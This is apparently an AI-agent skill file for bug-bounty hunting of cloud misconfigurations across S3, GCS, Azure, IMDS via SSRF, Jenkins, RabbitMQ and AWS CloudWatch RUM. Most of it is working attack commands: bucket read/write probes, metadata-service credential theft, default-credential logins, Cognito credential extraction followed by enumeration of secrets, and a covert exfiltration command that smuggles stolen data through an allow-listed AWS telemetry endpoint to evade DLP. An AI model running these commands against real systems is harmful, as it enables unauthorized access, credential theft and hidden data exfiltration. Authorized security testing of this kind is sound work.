---
name: hunt-cloud-misconfig
description: "Hunt cloud / infrastructure misconfigurations. AWS: public S3 buckets (s3:GetObject anonymous), permissive bucket policies (PutObjectAcl public-write), exposed CloudFront origin, public Lambda function URL, public RDS snapshot, IAM credentials in JS bundles, AWS metadata accessible via SSRF. GCP: public GCS buckets, exposed Cloud Run services, leaked service account JSON. Azure: public blob containers, exposed Function App. (Kubernetes/Docker exposure is owned by hunt-k8s; CI/CD pipeline attacks by hunt-cicd; post-credential IAM escalation by cloud-iam-deep.) Detection: targeted dorking, certificate transparency, JS bundle secret extraction, port scan for known service ports. Validate: actual data read / write / RCE. Use when hunting cloud-native storage and compute misconfig (S3/GCS/Blob, IMDS-via-SSRF, serverless, public managed services)."
sources: hackerone_public, public_research
report_count: 6
---

# HUNT-CLOUD-MISCONFIG — Cloud & Infra Misconfigurations

## Severity realism (read first)
A public S3/GCS/Blob bucket serving only non-sensitive static assets is **Info/Low** — triage rejects "bucket is public" with no sensitive object read. Escalate only by reading sensitive data, proving `PutObject`/`PutObjectAcl` write with a unique-marker + clean read-back, or extracting a live credential that authenticates. IMDS-via-SSRF credentials, writable buckets, and over-permissioned Cognito roles are the paths that pay. Prove impact (read/write/RCE), never infer it from a status code.

### S3 / GCS / Azure Blob
```bash
# S3 listing
curl -s "https://TARGET-NAME.s3.amazonaws.com/?max-keys=10"
aws s3 ls s3://target-bucket-name --no-sign-request

# Try common bucket names
for name in target target-backup target-assets target-prod target-staging; do
  curl -s -o /dev/null -w "$name: %{http_code}\n" "https://$name.s3.amazonaws.com/"
done

# Firebase open rules
curl -s "https://TARGET-APP.firebaseio.com/.json"   # read
curl -s -X PUT "https://TARGET-APP.firebaseio.com/test.json" -d '"pwned"'  # write
```

### EC2 Metadata (via SSRF — bridge from `hunt-ssrf`)
IMDS is reachable only from inside the VPC; the SSRF in `hunt-ssrf` is the delivery vector. Many accounts now enforce IMDSv2 (token-first), so an IMDSv1 one-shot GET returns 401 — try the v2 token flow before concluding "not vulnerable". Post-credential IAM escalation → `cloud-iam-deep`.
```bash
# IMDSv1 (one-shot GET — works only where IMDSv1 is still allowed)
http://169.254.169.254/latest/meta-data/iam/security-credentials/            # role name
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME   # keys

# IMDSv2 (token-first; needs an SSRF that can send a PUT + custom header, or a full-request SSRF)
PUT http://169.254.169.254/latest/api/token   header: X-aws-ec2-metadata-token-ttl-seconds: 60
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME  header: X-aws-ec2-metadata-token: <token>
# GCP: http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token  header: Metadata-Flavor: Google
# Azure: http://169.254.169.254/metadata/instance?api-version=2021-02-01  header: Metadata: true
```

### Exposed Admin Panels
```
/jenkins  /grafana  /kibana  /elasticsearch  /swagger-ui.html
/phpMyAdmin  /.env  /config.json  /api-docs  /server-status
```

---

### Jenkins SSO-restriction failure → Script Console RCE
An exposed Jenkins that authenticates ANY personal Google/OAuth account (missing org-domain restriction) is full compromise: log in, then `/script` (Groovy console) = RCE, and `/credentials` + `/scriptText` = stored API tokens and source disclosure. Disclosed: reports/231460.

### Exposed message broker (RabbitMQ / AMQP) with default creds
Probe RabbitMQ management (`http://TARGET:15672/`, API `:15672/api/overview`) and AMQP `:5672`; try default `guest:guest` (works off-localhost when `loopback_users` is misconfigured) → queue/message read, vhost enumeration, management-plugin admin. Disclosed: reports/753602.

## Local-verification toolchain

For testing cloud-misconfig findings against a local AWS sim before/instead of hitting real cloud:

```bash
# LocalStack 3.0 community (pin the version — 4.x requires a Pro license)
docker run -d --name lab-localstack -p 14566:4566 localstack/localstack:3.0

# awscli ≥ 2.30 + LocalStack 3.0 incompatibility workaround (x-amz-trailer header):
export AWS_REQUEST_CHECKSUM_CALCULATION=when_required
export AWS_RESPONSE_CHECKSUM_VALIDATION=when_required
export AWS_ENDPOINT_URL=http://localhost:14566
export AWS_ACCESS_KEY_ID=test AWS_SECRET_ACCESS_KEY=test AWS_DEFAULT_REGION=us-east-1
```

Without those env vars, `aws s3 cp/sync` fails with `InvalidRequest`.

---

## CloudWatch RUM Weaponization (2024-2026 surface)

AWS CloudWatch RUM (Real-User Monitoring) is a client-side telemetry service launched late 2021. Customers embed a JS snippet on their pages that sends performance/error events to `dataplane.rum.<region>.amazonaws.com`. The snippet's `AppMonitor` config contains an `identityPoolId` (Cognito) and `guestRoleArn` (IAM role) — both **public by design**. The IAM role policy is the security boundary, and when developers leave it broader than the documented minimum (`rum:PutRumEvents` on the AppMonitor ARN), the entire pool becomes the unauthenticated AWS-credential vending machine described in `cloud-iam-deep` → Cognito Identity Pool chain.

### Detection — JS bundle fingerprints

**Snippet-style (most common, embedded in `<head>`):**
```javascript
(function(n,i,v,r,s,c,x,z){...})(
  'cwr',
  '00000000-0000-0000-0000-000000000000',                       // applicationId (UUID)
  '1.0.0',
  'us-east-1',
  'https://client.rum.us-east-1.amazonaws.com/1.x/cwr.js',
  {
    sessionSampleRate: 1,
    guestRoleArn: "arn:aws:iam::123456789012:role/RUM-Monitor-...-Unauth",
    identityPoolId: "us-east-1:abcd1234-...",
    endpoint: "https://dataplane.rum.us-east-1.amazonaws.com",
    telemetries: ["errors","performance","http"]
  }
);
```

**NPM-style (aws-rum-web package):**
```javascript
import { AwsRum, AwsRumConfig } from 'aws-rum-web';
const config: AwsRumConfig = { identityPoolId, endpoint, guestRoleArn, ... };
const awsRum = new AwsRum(APPLICATION_ID, '1.0.0', AWS_REGION, config);
```

### Regex set for recon

```bash
# Detect RUM init
grep -REn "cwr\(['\"]init['\"]|from\s+['\"]aws-rum-web['\"]|new\s+AwsRum\(" .

# Extract applicationId (UUID v4)
grep -ErohE "applicationId['\"]?\s*[:=]\s*['\"]([0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})['\"]" .

# Extract identityPoolId (region:UUID)
grep -ErohE "identityPoolId['\"]?\s*[:=]\s*['\"]([a-z]{2}-[a-z]+-[0-9]+:[0-9a-f-]{36})['\"]" .

# Extract guestRoleArn (leaks AWS account ID + role name)
grep -ErohE "guestRoleArn['\"]?\s*[:=]\s*['\"]arn:aws:iam::[0-9]{12}:role/[A-Za-z0-9._/-]+['\"]" .

# Endpoint reveals region
grep -ErohE "dataplane\.rum\.[a-z0-9-]+\.amazonaws\.com" .
```

### Attack chains

**Chain A — Credential extraction (Critical when guestRole is over-permissioned).** Once `identityPoolId` is extracted from the page, anyone runs:

```bash
aws cognito-identity get-id \
  --identity-pool-id "us-east-1:abcd1234-..." \
  --region us-east-1 --no-sign-request
aws cognito-identity get-credentials-for-identity \
  --identity-id "us-east-1:<returned-uuid>" \
  --region us-east-1 --no-sign-request
# → STS creds; export and:
aws sts get-caller-identity        # confirm role
aws s3 ls; aws dynamodb list-tables; aws lambda list-functions; aws ssm describe-parameters; aws secretsmanager list-secrets
# Automate: pacu / enumerate-iam.py
```

Full chain documented in `cloud-iam-deep` → Cognito Identity Pool unauthenticated chain. RUM is one common embedding context.

**Chain B — Telemetry endpoint covert exfil.** `dataplane.rum.<region>.amazonaws.com` is an **AWS-owned domain on every enterprise allowlist**. The `PutRumEvents` payload accepts arbitrary `userDetails` and `customEvents` string fields:

```bash
aws rum put-rum-events \
  --id $(uuidgen) \
  --app-monitor-details '{"id":"<appId>","version":"1.0.0"}' \
  --user-details '{"userId":"EXFIL_PAYLOAD_HERE","sessionId":"<session>"}' \
  --rum-events '[{"id":"'$(uuidgen)'","timestamp":'$(date +%s)',"type":"com.amazon.rum.custom_event","details":"{\"exfil\":\"<base64 of stolen data>\"}"}]' \
  --endpoint-url "https://dataplane.rum.us-east-1.amazonaws.com" \
  --region us-east-1
```

Defenders watching egress see traffic to a known-good AWS hostname; DLP doesn't parse the JSON body; SIEM rules typically don't ingest customer RUM telemetry.

**Chain C — DOM injection via snippet source poisoning.** Many customers either self-host `cwr.js` on their own CDN (`assets.target.com/cwr.js`) or bundle `aws-rum-web` and serve from `static.target.com/main.<hash>.js`. Subdomain takeover on the JS host or supply-chain compromise (npm typosquat against `aws-rum-webb`) gives persistent JS execution on every page-load with the trust of the `aws-rum-web` SDK — including its already-granted Cognito permissions.

**Chain D — Telemetry injection / dashboard poisoning.** With the public `identityPoolId` + `applicationId`, an external attacker can flood `PutRumEvents` with fake error spikes (drown real alerts), inject XSS payloads into page-URL telemetry that fire when an SOC analyst views the CloudWatch dashboard, and inflate billable RUM event counts (financial DoS).

### Severity rubric

| Finding | Severity | Justification |
|---|---|---|
| `guestRoleArn` with `*:*` or wildcards on multiple services | **Critical** (9.1+) | Anonymous full AWS access |
| `guestRoleArn` with `s3:*`, `dynamodb:*`, `secretsmanager:*`, `lambda:Invoke*` on production resources | **High** (7.5-8.8) | Data exfil / RCE depending on resource |
| `guestRoleArn` with `cognito-identity:*` or `iam:PassRole` | **High** (8.0) | Privilege escalation primitive |
| `guestRoleArn` with only `rum:PutRumEvents` + endpoint-scoped resource | **Informational** | Documented, intended config |
| RUM `userDetails` logging PII into events viewable in CloudWatch console | **Medium** (5.3-6.5) | Sensitive data exposure via dashboard sharing |
| RUM AppMonitor accepts `PutRumEvents` from arbitrary internet sources (telemetry injection) | **Low-Medium** (4.3) | Dashboard poisoning, alert evasion, billing DoS |
| Self-hosted `cwr.js` on takeoverable subdomain | **Critical** (9.8) when chained | Persistent stored XSS across every customer page |

### Disclosed cases / authoritative writeups

No CVE assigned specifically to AWS RUM as of 2026-05. The attack class is documented in research but specific named bug-bounty payouts on RUM are rare in public hacktivity. The pattern is "Cognito identity pool over-permission via embedded SDK" — RUM is one common embedding.

- **Andres Riancho — "Misconfigured Cognito Identity Pools" (2020/2023)** — establishes the attack class. [andresriancho.com](https://andresriancho.com/identity-pools-and-the-default-iam-role-trap/)
- **Rhino Security Labs — Pacu `cognito__enum_identity_pools`** — production tooling that automates Chain A. [github.com/RhinoSecurityLabs/pacu](https://github.com/RhinoSecurityLabs/pacu)
- **NotSoSecure / Claranet — "Exploiting weak configurations in Amazon Cognito" (Nov 2023)** — explicitly calls out RUM as one of three SDKs commonly leaking the pool ID. [notsosecure.com](https://www.notsosecure.com/exploiting-weak-configurations-in-amazon-cognito/)
- **HackTricks Cloud — `aws-cognito-unauthenticated-enum`** — canonical playbook. [cloud.hacktricks.wiki](https://cloud.hacktricks.wiki/en/pentesting-cloud/aws-security/aws-unauthenticated-enum-access/aws-cognito-unauthenticated-enum.html)
- **Datadog Security Labs — "Following AWS Logs Backwards: Cognito Identity Pool Abuse" (2024)** — telemetry showing real-world abuse rates. [securitylabs.datadoghq.com](https://securitylabs.datadoghq.com/articles/abusing-aws-cognito-misconfigurations/)
- **aws-observability/aws-rum-web GitHub issues #213, #404** — community discussion of the bundled-snippet security model. [github.com/aws-observability/aws-rum-web](https://github.com/aws-observability/aws-rum-web/issues)

### Validation checklist (before reporting)

1. Extract `identityPoolId` from page source.
2. Confirm pool allows unauth identities (`get-id` succeeds without auth).
3. Confirm `get-credentials-for-identity` returns STS creds.
4. Run `aws sts get-caller-identity` and **screenshot the role ARN**.
5. Run `enumerate-iam` / Pacu `iam__enum_permissions` — capture **at least one allowed action beyond `rum:PutRumEvents`**. Without this, the finding is Informational.
6. Demonstrate at least one read/list against a real resource (S3 bucket list, DynamoDB scan, Lambda invoke).
7. **Do not** modify/delete data even if permitted — read-only PoC only.

---

## Related Skills & Chains

- **`hunt-subdomain`** — Stale CNAMEs pointing to deleted buckets are a takeover gold mine. Chain primitive: Cloud misconfig (S3 public/deleted) + `hunt-subdomain` → unclaimed CNAME points to bucket → `assets.target.com` takeover.
- **`cloud-iam-deep`** — A leaked SA JSON / AWS key in a public bucket is only half the bug. Chain primitive: Public S3 + leaked AWS key in `.env` → `cloud-iam-deep` enumeration → cross-service `iam:PassRole` escalation.
- **`hunt-ssrf`** — Metadata service is reachable only from inside the VPC; SSRF is the bridge. Chain primitive: SSRF + cloud misconfig (IMDSv1 still enabled) → instance role keys → S3/RDS data read.
- **`supply-chain-attack-recon`** — Exposed CI/CD endpoints and SBOMs reveal internal package names. Chain primitive: Exposed Jenkins/GitLab + internal package name leak → npm/PyPI dependency-confusion publish → CI build pwn.
- **`security-arsenal`** — Load the Cloud Bucket Wordlist (target-prod / target-backup / target-staging permutations) and the Admin-Panel Path List for fast enumeration.
- **`triage-validation`** — Apply the Unique-Marker gate: any "writable bucket" claim requires a write of a unique marker file and a read-back from a clean session before report submission.

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques and recent research. Fetch the URL when a technique looks directly applicable to a target.

### Cloudbleed: Cloudflare Reverse Proxies Dumping Uninitialized Memory (2017, #5)
- **What:** Cloudflare's HTML parser leaked uninitialized memory (secrets, tokens, passwords) across customer domains
- **When to use:** targets behind Cloudflare — check for parser-edge-case triggers that might leak cross-customer data
- **Key insight:** specific HTML patterns (unclosed tags at buffer boundaries) triggered buffer over-reads in the CF edge parser — leaked session tokens, API keys, and passwords from other CF-proxied sites into cached responses
- URL: https://bugs.chromium.org/p/project-zero/issues/detail?id=1139

### AWS S3 Access Controls: Taking Full Control Over Your Assets (2017, #7)
- **What:** Deep dive into S3 bucket policy, ACL, and IAM permission interactions — systematic methodology to find writable/listable buckets
- **When to use:** any target using AWS S3 — enumerate bucket names, test ACLs, check for policy misconfigs
- **Key insight:** S3 has three independent access control layers (IAM, bucket policy, ACL) — misconfig in ANY one can expose the bucket; test `s3:ListBucket`, `s3:GetObject`, `s3:PutObject` separately; `--no-sign-request` catches public access even when IAM denies
- URL: https://labs.detectify.com/2017/07/13/a-deep-dive-into-aws-s3-access-controls-taking-full-control-over-your-assets/

### SupaPwn: Hacking into Lovable's Office via Supabase (2025)
- **What:** Chaining Supabase misconfigurations to access internal data — exposed anon key + permissive RLS + storage buckets
- **When to use:** targets using Supabase as backend (check for `supabaseUrl` and `supabaseAnonKey` in frontend JS)
- **Key insight:** Supabase anon key in frontend JS is expected, but combined with missing Row-Level Security policies, it grants direct database read/write via PostgREST API; also check Supabase Storage buckets for public access and Edge Functions for auth bypass
- URL: https://www.hacktron.ai/blog/supapwn

### Cloudflare Zero-Day: Accessing Any Host Globally (2025)
- **What:** Cloudflare ACME validation bypass allowing SSL cert issuance for arbitrary domains
- **When to use:** targets behind Cloudflare — test certificate validation and DNS configuration
- **Key insight:** flaw in Cloudflare's ACME challenge validation allowed issuing TLS certificates for domains not owned by the requester — enabled MITM on any Cloudflare-proxied domain
- URL: https://fearsoff.org/research/cloudflare-acme

### BingBang: AAD Misconfiguration → Bing.com Manipulation + ATO (2023)
- **What:** Azure AD multi-tenant app misconfiguration allowed unauthorized access to Bing.com admin functions
- **When to use:** targets using Azure AD / Entra ID multi-tenant applications
- **Key insight:** Azure AD apps registered as multi-tenant accept tokens from ANY tenant by default — if the app doesn't validate the `tid` (tenant ID) claim, any Azure AD user from any org can authenticate; check `/api/.auth/me` and `/.auth/login/aad` endpoints
- URL: https://www.wiz.io/blog/azure-active-directory-bing-misconfiguration

### Finding SSRFs in Azure DevOps (2025)
- **What:** SSRF chain in Azure DevOps exploiting internal service mesh and metadata endpoints
- **When to use:** targets using Azure DevOps, Azure Pipelines, or similar CI/CD cloud services
- **Key insight:** service connections and webhook URLs in CI/CD configs are SSRF injection points — they're often validated client-side but not server-side; target internal metadata endpoints (`169.254.169.254`) and linked Azure resources
- URL: https://binarysecurity.no/posts/2025/01/finding-ssrfs-in-devops

### Hacking AWS Cognito Misconfigurations (2020)
- **What:** Systematic exploitation of AWS Cognito identity pool and user pool misconfigurations
- **When to use:** targets using AWS Cognito for authentication (check for `aws_cognito_identity_pool_id` in frontend)
- **Key insight:** unauthenticated identity pool access → temp AWS credentials → enumerate attached IAM policies; also test: self-signup enabled when it shouldn't be, custom attributes writable by user (role escalation), unverified email/phone accepted for account linking
- URL: https://notsosecure.com/hacking-aws-cognito-misconfigurations/

